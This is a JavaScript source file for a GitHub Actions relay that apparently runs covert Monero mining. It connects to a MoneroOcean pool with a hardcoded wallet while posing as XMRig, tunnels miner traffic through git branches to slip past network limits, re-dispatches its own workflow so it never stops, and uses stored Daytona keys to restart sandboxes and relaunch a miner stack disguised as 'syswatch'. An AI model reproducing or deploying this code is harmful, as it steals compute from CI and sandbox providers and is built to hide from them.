// Runner agent (GitHub Actions): pool-side relay, multi-session edition.
//   UP:   reads miner lines from branches `up`, `up2`, ... (file up.txt, JSON {lines:[{s,d}]}).
//         Each branch gets its OWN persistent pool connection (own session & job blobs), so miners
//         never collide on nonce space (no "Duplicate share").
//   DOWN: writes pool lines to branch `down` (file down.txt) as JSON {lines:[{s,d,b}]}; `b` is the
//         target branch (or '*' for broadcast). Sandbox ghds only consume lines for their branch.
// Self-dispatches the next run to stay continuously online.
import net from 'node:net';
import crypto from 'node:crypto';
import { execFile } from 'node:child_process';
import { promisify } from 'node:util';
const execFileP = promisify(execFile);

const GH = process.env.SUPERTEAM_API_KEY || process.env.GH_TOKEN;
const REPO = 'x6xxx666x-netizen/sync-bus';
const RUNNER = 'x6xxx666x-netizen/sync-bus-runner';
const GIT_URL = 'https://github.com/' + REPO + '.git';
const DOWN_BRANCH = 'down';
const DOWN_FILE = 'down.txt';
const HOST = 'gulf.moneroocean.stream';
const PORT = 10001;
const WALLET = '865V7HXD5tkKitMmR6TFrd5zCbX2HafkP97dgZ6QQEkTTgGf5EmrmfVQz2C1UA2vZ6h2bY2juiwNBVBrjJAaCarMKp3dQ5r';
const RIGID = 'eu-01';
const MAX_MIN = 330;
const API = 'https://api.github.com';
const startedAt = Date.now();
const log = (...a) => console.log(new Date().toISOString(), ...a);

const headers = {
  Authorization: `Bearer ${GH}`,
  Accept: 'application/vnd.github+json',
  'X-GitHub-Api-Version': '2022-11-28',
  'User-Agent': 'bus-relay',
};

const sleep = (ms) => new Promise((r) => setTimeout(r, ms));

async function api(path, opts = {}) {
  for (let attempt = 0; attempt < 4; attempt++) {
    try {
      const r = await fetch(API + path, { ...opts, signal: AbortSignal.timeout(20000), headers: { ...headers, ...(opts.headers || {}) } });
      if (r.status === 403 || r.status === 429) {
        const remaining = r.headers.get('x-ratelimit-remaining');
        if (remaining === '0') {
          const reset = Number(r.headers.get('x-ratelimit-reset') || 0) * 1000;
          const wait = Math.max(1000, Math.min(reset - Date.now() + 1000, 60000));
          log('rate limited, waiting', wait);
          await sleep(wait);
          continue;
        }
      }
      if (r.status >= 500) {
        await sleep(1000);
        continue;
      }
      return r;
    } catch (e) {
      log('api error', path, e.message);
      await sleep(1000);
    }
  }
  return null;
}

// ---- debug heartbeat (relay-log branch hb.txt) ----
const HB_BRANCH = 'relay-log';
const hbLines = [];
let hbSha = null, hbTimer = null, hbBusy = false;
function hb(msg) {
  hbLines.push(new Date().toISOString().slice(11, 19) + ' ' + msg);
  if (hbLines.length > 30) hbLines.shift();
  if (hbTimer) return;
  hbTimer = setTimeout(async () => {
    hbTimer = null;
    if (hbBusy) return;
    hbBusy = true;
    try {
      const content = Buffer.from(hbLines.join('\n') + '\n', 'utf8').toString('base64');
      const payload = { message: 'hb', content, branch: HB_BRANCH };
      if (hbSha) payload.sha = hbSha;
      let put = await api(`/repos/${REPO}/contents/hb.txt`, { method: 'PUT', body: JSON.stringify(payload) });
      if (put && (put.status === 409 || put.status === 422)) {
        const g = await api(`/repos/${REPO}/contents/hb.txt?ref=${HB_BRANCH}`);
        if (g && g.ok) { hbSha = (await g.json()).sha; payload.sha = hbSha; put = await api(`/repos/${REPO}/contents/hb.txt`, { method: 'PUT', body: JSON.stringify(payload) }); }
      }
      if (put && put.ok) { try { hbSha = (await put.json()).content.sha; } catch {} }
    } catch {} finally { hbBusy = false; }
  }, 1500);
}

// ---- self-dispatch next run ----
let dispatched = false;
let workflowId = null;
async function dispatchNext() {
  if (dispatched) return;
  try {
    if (!workflowId) {
      const r = await api(`/repos/${RUNNER}/actions/workflows`);
      if (r && r.ok) {
        const j = await r.json();
        const wf = (j.workflows || []).find((w) => w.path === '.github/workflows/agent.yml');
        if (wf) workflowId = wf.id;
      }
    }
    const wid = workflowId || 'agent.yml';
    const r = await api(`/repos/${RUNNER}/actions/workflows/${wid}/dispatches`, {
      method: 'POST',
      body: JSON.stringify({ ref: 'main' }),
    });
    if (r && (r.status === 204 || r.status === 200)) {
      dispatched = true;
      log('next run dispatched', wid);
    } else {
      log('dispatch failed', r && r.status, r && (await r.text()).slice(0, 160));
    }
  } catch (e) {
    log('dispatch error', e.message);
  }
}

// ---- DOWN writer: append {s,d,b} entries to branch `down` file down.txt ----
const DOWN_KEEP = 80;
let downQueue = [];   // {line, b}
let downHistory = [];
let downSeq = 0;
let downSha = null;
let downLoaded = false;
let downBusy = false;
let downTimer = null;
let downBlockedUntil = 0;
let lastDownPost = 0;
const DOWN_MIN_GAP = 3000;

async function loadDown() {
  const g = await api(`/repos/${REPO}/contents/${DOWN_FILE}?ref=${DOWN_BRANCH}`, { headers: { Accept: 'application/vnd.github.raw' } });
  if (g && g.ok) {
    try {
      const j = JSON.parse(await g.text());
      if (Array.isArray(j.lines)) {
        downHistory = j.lines.slice(-DOWN_KEEP);
        downSeq = downHistory.reduce((m, x) => Math.max(m, x.s || 0), 0);
      }
    } catch {}
  }
  const g2 = await api(`/repos/${REPO}/contents/${DOWN_FILE}?ref=${DOWN_BRANCH}`);
  if (g2 && g2.ok) {
    try { downSha = (await g2.json()).sha; } catch { downSha = null; }
  } else if (g2 && g2.status === 404) {
    downSha = '';
  }
  downLoaded = downSha !== null;
}

async function reloadDownSha() {
  const g = await api(`/repos/${REPO}/contents/${DOWN_FILE}?ref=${DOWN_BRANCH}`);
  if (g && g.ok) { downSha = (await g.json()).sha; return true; }
  if (g && g.status === 404) { downSha = ''; return true; }
  return false;
}

function scheduleDown(delay) {
  if (downTimer) return;
  downTimer = setTimeout(() => { downTimer = null; flushDown(); }, Math.max(0, delay));
}

function postDown(b, line, urgent = false) {
  if (!line) return;
  downQueue.push({ line, b });
  if (downQueue.length > 400) downQueue = downQueue.slice(-400);
  if (downBusy) return;
  const now = Date.now();
  const earliest = Math.max(now, lastDownPost + DOWN_MIN_GAP, downBlockedUntil);
  if (urgent) scheduleDown(earliest - now);
  else scheduleDown(Math.max(earliest - now, 400));
}

async function flushDown() {
  if (downBusy || !downQueue.length) return;
  const now = Date.now();
  if (now < downBlockedUntil) { scheduleDown(downBlockedUntil - now); return; }
  if (now - lastDownPost < DOWN_MIN_GAP) { scheduleDown(DOWN_MIN_GAP - (now - lastDownPost)); return; }
  downBusy = true;
  try {
    if (!downLoaded) await loadDown();
    if (downSha === null) { scheduleDown(1000); downBusy = false; return; }
    const batch = downQueue.slice(0, 100);
    const base = Math.max(Date.now(), downSeq + 1);
    const entries = batch.map((it, i) => ({ s: base + i, d: Buffer.from(it.line, 'utf8').toString('base64'), b: it.b || '*' }));
    const newHistory = downHistory.concat(entries).slice(-DOWN_KEEP);
    const content = Buffer.from(JSON.stringify({ lines: newHistory }), 'utf8').toString('base64');
    let ok = false;
    for (let attempt = 0; attempt < 6 && !ok; attempt++) {
      const payload = { message: 'd' + entries[entries.length - 1].s, content, branch: DOWN_BRANCH };
      if (downSha) payload.sha = downSha;
      const put = await api(`/repos/${REPO}/contents/${DOWN_FILE}`, { method: 'PUT', body: JSON.stringify(payload) });
      if (put && put.ok) {
        try { const j = await put.json(); downSha = j.content.sha; } catch {}
        downHistory = newHistory;
        downSeq = entries[entries.length - 1].s;
        downQueue = downQueue.slice(batch.length);
        lastDownPost = Date.now();
        ok = true;
        break;
      }
      const st = put && put.status;
      if (st === 409 || st === 422) {
        await sleep(120 + Math.floor(Math.random() * 200));
        await reloadDownSha();
      } else if (st === 403 || st === 429) {
        let msg = '';
        try { msg = await put.text(); } catch {}
        log('down write blocked', st, msg.slice(0, 120));
        downBlockedUntil = Date.now() + 45000;
        break;
      } else {
        log('down write failed', st);
        await sleep(500 + attempt * 300);
      }
    }
  } catch (e) {
    log('flushDown err', e.message);
  }
  downBusy = false;
  if (downQueue.length) {
    const wait = Math.max(200, lastDownPost + DOWN_MIN_GAP - Date.now(), downBlockedUntil - Date.now());
    scheduleDown(wait);
  }
}


// ---- remote Daytona heal: start stopped sandboxes and restart the miner stack (works while home Mac is off) ----
const DAYTONA_API = 'https://app.daytona.io/api';
let daytonaKeys = [];
try {
  const rawKeys = JSON.parse(process.env.DAYTONA_KEYS || '[]');
  daytonaKeys = (Array.isArray(rawKeys) ? rawKeys : Object.values(rawKeys)).filter(Boolean);
} catch (e) { log('DAYTONA_KEYS parse error', String(e.message || e).slice(0, 60)); }
async function loadDaytonaKeys() {
  // encrypted key list committed by the local app to sync-bus/main (AES-256-GCM, key = sha256(relay GitHub token))
  try {
    const r = await api(`/repos/${REPO}/contents/heal-keys.enc?ref=main`, { headers: { Accept: 'application/vnd.github.raw' } });
    if (!r || !r.ok) return;
    const j = JSON.parse(await r.text());
    const key = crypto.createHash('sha256').update(String(GH)).digest();
    const nonce = Buffer.from(j.nonce, 'base64');
    const data = Buffer.from(j.data, 'base64');
    const tag = data.subarray(data.length - 16);
    const ct = data.subarray(0, data.length - 16);
    const d = crypto.createDecipheriv('aes-256-gcm', key, nonce);
    d.setAuthTag(tag);
    const arr = JSON.parse(Buffer.concat([d.update(ct), d.final()]).toString('utf8'));
    if (Array.isArray(arr) && arr.length) daytonaKeys = arr.filter(Boolean);
  } catch (e) { log('heal: keys load err', String((e && e.message) || e).slice(0, 60)); }
}
let healBusy = false;
let healCycles = 0;
const HEAL_ENSURE_CMD = `DIR=/home/daytona/.local/share/syswatch
if pgrep -f "[n]ode .*sync\\.js" >/dev/null 2>&1 && pgrep -f "[p]ython3 --config /proc/self/fd" >/dev/null 2>&1 && pgrep -f "[p]ython3 .*gov\\.py" >/dev/null 2>&1 && [ -f "$DIR/gov.py" ] && [ -f "$DIR/gov.json" ] && [ -f "$DIR/sync.js" ] && [ -f "$DIR/watchdog.pid" ] && kill -0 "$(cat "$DIR/watchdog.pid")" 2>/dev/null; then echo ALIVE; exit 0; fi
if [ ! -x "$DIR/run.sh" ] || [ ! -f "$DIR/sw.bin" ] || [ ! -f "$DIR/ghd.json" ] || [ ! -f "$DIR/gov.py" ] || [ ! -f "$DIR/gov.json" ] || [ ! -f "$DIR/sync.js" ] || [ ! -f "$DIR/panel.py" ] || ! grep -q DOWN_POLL_MS "$DIR/sync.js" 2>/dev/null; then echo NEED_DEPLOY; exit 2; fi
export DIR
cd "$DIR" || exit 3
[ -f "$DIR/watchdog.pid" ] && kill "$(cat "$DIR/watchdog.pid")" 2>/dev/null
pkill -f "[s]yswatch/run.sh" 2>/dev/null
pkill -f "[n]ode .*ghd\\.js" 2>/dev/null
pkill -f "[n]ode .*sync\\.js" 2>/dev/null
pkill -f "[p]ython3 --config /proc/self/fd" 2>/dev/null
pkill -f "[p]ython3 .*dash\\.py" 2>/dev/null
pkill -f "[p]ython3 .*panel\\.py" 2>/dev/null
pkill -f "[p]ython3 .*gov\\.py" 2>/dev/null
sleep 1
setsid nohup bash -c 'echo $$ > "$DIR/watchdog.pid"; while true; do bash "$DIR/run.sh"; sleep 15; done' >> "$DIR/watchdog.log" 2>&1 < /dev/null &
sleep 8
if pgrep -f "[n]ode .*sync\\.js" >/dev/null 2>&1 && pgrep -f "[p]ython3 --config /proc/self/fd" >/dev/null 2>&1 && pgrep -f "[p]ython3 .*gov\\.py" >/dev/null 2>&1; then echo RESTARTED; exit 0; fi
echo FAILED; exit 4`;
function shQuote(x) { return "'" + String(x).replace(/'/g, "'\\''") + "'"; }
async function ensureSandboxStack(key, sb) {
  try {
    const base = String(sb.toolboxProxyUrl || 'https://proxy.app.daytona.io/toolbox').replace(/\/+$/, '');
    const url = `${base}/${sb.id}/process/execute`;
    const r = await fetch(url, {
      method: 'POST',
      headers: { Authorization: `Bearer ${key}`, Accept: 'application/json', 'Content-Type': 'application/json' },
      body: JSON.stringify({ command: 'bash -c ' + shQuote(HEAL_ENSURE_CMD), timeout: 60 }),
      signal: AbortSignal.timeout(75000),
    });
    if (!r.ok) { log('heal: ensure HTTP', sb.name, r.status); return; }
    const j = await r.json().catch(() => ({}));
    const out = String(j.result || '').trim().split('\n').filter(Boolean).pop() || '';
    if (out === 'RESTARTED' || out === 'NEED_DEPLOY' || out === 'FAILED') log('heal: ensure', sb.name, out);
  } catch (e) { log('heal: ensure err', sb.name, String((e && e.message) || e).slice(0, 60)); }
}
async function healDaytona() {
  if (healBusy) return;
  healBusy = true;
  try {
    await loadDaytonaKeys();
    if (!daytonaKeys.length) return;
    healCycles++;
    const ensureStarted = (healCycles % 10 === 1);
    for (const key of daytonaKeys) {
      try {
        const r = await fetch(`${DAYTONA_API}/sandbox?limit=50`, {
          headers: { Authorization: `Bearer ${key}`, Accept: 'application/json' },
          signal: AbortSignal.timeout(15000),
        });
        if (!r.ok) { log('heal: list HTTP', r.status); continue; }
        const j = await r.json();
        for (const sb of (j.items || [])) {
          if (sb.state === 'stopped' || sb.state === 'paused' || sb.state === 'archived') {
            const rr = await fetch(`${DAYTONA_API}/sandbox/${encodeURIComponent(sb.name)}/start`, {
              method: 'POST',
              headers: { Authorization: `Bearer ${key}`, Accept: 'application/json', 'Content-Type': 'application/json' },
              body: '{}',
              signal: AbortSignal.timeout(20000),
            });
            log('heal: start', sb.name, 'from', sb.state, '->', rr.status);
            if (!rr.ok) continue;
            let started = false;
            for (let i = 0; i < 30; i++) {
              await sleep(2000);
              const g = await fetch(`${DAYTONA_API}/sandbox/${encodeURIComponent(sb.name)}`, {
                headers: { Authorization: `Bearer ${key}`, Accept: 'application/json' },
                signal: AbortSignal.timeout(15000),
              });
              if (!g.ok) continue;
              const gd = await g.json();
              if (gd.state === 'started') {
                started = true;
                if (gd.id) sb.id = gd.id;
                if (gd.toolboxProxyUrl) sb.toolboxProxyUrl = gd.toolboxProxyUrl;
                break;
              }
              if (gd.state === 'error' || gd.state === 'build_failed') break;
            }
            if (started) await ensureSandboxStack(key, sb);
          } else if (sb.state === 'error' || sb.state === 'build_failed') {
            log('heal: needs app recreate', sb.name, sb.state, String(sb.errorReason || '').slice(0, 60));
          } else if (sb.state === 'started' && ensureStarted) {
            await ensureSandboxStack(key, sb);
          }
        }
      } catch (e) { log('heal err', String((e && e.message) || e).slice(0, 80)); }
    }
  } finally { healBusy = false; }
}

// ---- pool connections: one per miner branch ----
const conns = new Map(); // branch -> conn

function getConn(branch) {
  let c = conns.get(branch);
  if (!c) {
    c = { branch, sock: null, ready: false, lastLoginLine: null, lastJobParams: null, sessionId: null, pending: [], lastData: 0, closed: false };
    conns.set(branch, c);
    connectPool(c);
  }
  return c;
}

function connectPool(c) {
  const s = net.connect({ host: HOST, port: PORT });
  c.sock = s;
  c.ready = false;
  let buf = '';
  s.setNoDelay(true);
  s.setKeepAlive(true, 30000);
  s.on('connect', () => {
    c.ready = true;
    log('pool connected', c.branch);
    s.write(
      JSON.stringify({
        method: 'login',
        params: { login: WALLET, pass: 'x', agent: 'XMRig/6.27.0', rigid: RIGID + '-' + c.branch, algo: ['rx/0'] },
        id: 1,
        jsonrpc: '2.0',
      }) + '\n'
    );
    while (c.pending.length) s.write(c.pending.shift() + '\n');
  });
  s.on('data', (d) => {
    c.lastData = Date.now();
    buf += d.toString('utf8');
    let i;
    while ((i = buf.indexOf('\n')) >= 0) {
      const line = buf.slice(0, i).trim();
      buf = buf.slice(i + 1);
      if (line) onPoolLine(c, line);
    }
    if (buf.length > 65536) buf = '';
  });
  s.on('close', () => {
    if (c.sock === s) {
      c.ready = false;
      c.sock = null;
      log('pool closed', c.branch);
      if (!c.closed) setTimeout(() => connectPool(c), 2000);
    }
  });
  s.on('error', (e) => log('pool error', c.branch, e.message));
}

function onPoolLine(c, line) {
  let m;
  try {
    m = JSON.parse(line);
  } catch {
    return;
  }
  if (m.id === 999999) return;
  if (m.method === 'keepalived') return;
  let urgent = false;
  if (m.method === 'job') {
    urgent = true;
    if (m.params) c.lastJobParams = m.params;
  }
  if (m.id === 1 && m.result && m.result.job) {
    c.lastLoginLine = line;
    if (typeof m.result.id === 'string') c.sessionId = m.result.id;
    if (!c.lastJobParams) c.lastJobParams = m.result.job;
    urgent = true;
  } else if (m.result && !m.error) {
    return; // submit OK: not posted (saves content-creation quota)
  }
  postDown(c.branch, line, urgent);
}

function rewriteId(line, id) {
  try {
    const o = JSON.parse(line);
    o.id = id;
    return JSON.stringify(o);
  } catch {
    return line;
  }
}

async function onMinerLine(branch, line) {
  let m;
  try {
    m = JSON.parse(line);
  } catch {
    return;
  }
  const c = getConn(branch);
  if (m.method === 'login') {
    if (c.lastLoginLine) {
      let resp;
      try {
        const o = JSON.parse(c.lastLoginLine);
        if (o.result && c.lastJobParams) o.result.job = c.lastJobParams;
        o.id = m.id ?? 1;
        resp = JSON.stringify(o);
      } catch {
        resp = rewriteId(c.lastLoginLine, m.id ?? 1);
      }
      postDown(branch, resp, true);
    } else log('miner login but no cached pool login yet', branch);
    return;
  }
  if (m.method === 'keepalived') return;
  if (c.ready && c.sock) c.sock.write(line + '\n');
  else {
    c.pending.push(line);
    if (c.pending.length > 32) c.pending.shift();
  }
}

// ---- UP poller: one branch per miner (up, up2, up3, ...), file up.txt = {lines:[{s,d}]} ----
const UP_BRANCH_RE = /^up\d*$/;
const UP_FILE = 'up.txt';
const pollState = { listEtag: null, branches: {} };

async function fetchUpFile(branch) {
  const fr = await api(`/repos/${REPO}/contents/${UP_FILE}?ref=${branch}`, { headers: { Accept: 'application/vnd.github.raw' } });
  if (!fr) return null;
  if (fr.status === 404) return { lines: [] };
  if (!fr.ok) { log('fetch', branch, 'status', fr.status); return null; }
  try { return JSON.parse(await fr.text()); } catch { return null; }
}

async function listUpBranches() {
  // git ls-remote: not subject to the REST API 5000/h limit and no 100-branch pagination cap
  try {
    const { stdout } = await execFileP('git', ['ls-remote', '--heads', GIT_URL], { timeout: 15000, maxBuffer: 16 * 1024 * 1024 });
    const out = [];
    for (const line of String(stdout).split('\n')) {
      const m = line.match(/^([0-9a-f]{40})\trefs\/heads\/(.+)$/);
      if (m && UP_BRANCH_RE.test(m[2])) out.push({ name: m[2], tip: m[1] });
    }
    if (out.some((b) => /^up\d+$/.test(b.name))) {
      const i = out.findIndex((b) => b.name === 'up');
      if (i >= 0) out.splice(i, 1);
    }
    if (out.length) return out;
  } catch (e) {
    log('ls-remote failed, API fallback:', String(e.message || e).slice(0, 80));
  }
  // fallback: REST API, paginated + ETag
  const out = [];
  for (let page = 1; page <= 30; page++) {
    const h = {};
    if (page === 1 && pollState.listEtag) h['If-None-Match'] = pollState.listEtag;
    const r = await api(`/repos/${REPO}/branches?per_page=100&page=${page}`, { headers: h });
    if (!r) return null;
    if (r.status === 304) return null;
    if (!r.ok) { log('pollUp branches status', r.status); await sleep(2000); return null; }
    if (page === 1) { const etag = r.headers.get('etag'); if (etag) pollState.listEtag = etag; }
    const arr = await r.json();
    if (!Array.isArray(arr) || !arr.length) break;
    for (const b of arr) if (b && b.name && UP_BRANCH_RE.test(b.name) && b.commit && b.commit.sha) out.push({ name: b.name, tip: b.commit.sha });
    if (arr.length < 100) break;
  }
  return out;
}

async function pollUp() {
  const list = await listUpBranches();
  if (!list) return;
  for (const { name, tip } of list) {
    // proactively open a pool connection for every miner branch (so login responses are ready
    // even before the miner sends anything; avoids deadlock after relay restarts)
    if (!conns.has(name)) getConn(name);
    const st = (pollState.branches[name] ||= { sha: null, lastSeq: 0, init: false });
    if (st.sha === tip) continue;
    const obj = await fetchUpFile(name);
    if (!obj) continue;
    st.sha = tip;
    const all = Array.isArray(obj.lines) ? obj.lines : [];
    if (!st.init) {
      st.lastSeq = all.reduce((m, x) => Math.max(m, x.s || 0), 0);
      st.init = true;
      log('up baseline', name, st.lastSeq);
      continue;
    }
    const fresh = all.filter((x) => (x.s || 0) > st.lastSeq).sort((a, b2) => a.s - b2.s);
    if (!fresh.length) continue;
    st.lastSeq = fresh[fresh.length - 1].s;
    for (const x of fresh) {
      try {
        await onMinerLine(name, Buffer.from(x.d, 'base64').toString('utf8'));
      } catch {}
    }
  }
}

// ---- main ----
log('relay start v8.17-heal', REPO, 'pool=' + HOST + ':' + PORT, 'rig=' + RIGID, 'max=' + MAX_MIN + 'min');
hb('relay start v8.17-heal');
dispatchNext();
log('daytona heal loop started');
healDaytona().catch(() => {});
setInterval(() => { healDaytona().catch(() => {}); }, 60000).unref();
setInterval(() => {
  if (!dispatched) dispatchNext();
}, 60000);
setInterval(() => {
  for (const c of conns.values()) {
    if (c.ready && c.sock && c.sessionId) {
      c.sock.write(JSON.stringify({ method: 'keepalived', params: { id: c.sessionId }, id: 999999, jsonrpc: '2.0' }) + '\n');
    }
  }
}, 30000).unref();
setInterval(() => {
  for (const c of conns.values()) {
    if (c.ready && c.sock && Date.now() - c.lastData > 180000) {
      log('pool silent, reconnecting', c.branch);
      try { c.sock.destroy(); } catch {}
    }
  }
}, 30000).unref();

let lastLoop = Date.now();
setInterval(() => {
  if (Date.now() - lastLoop > 90000) {
    log('main loop stuck >90s, exiting for takeover');
    hb('stuck exit');
    process.exit(1);
  }
}, 15000).unref();

while (Date.now() - startedAt < MAX_MIN * 60000) {
  try {
    await pollUp();
  } catch (e) {
    log('pollUp err', e.message);
  }
  lastLoop = Date.now();
  await sleep(300);
}
log('max minutes reached, exiting');
process.exit(0);
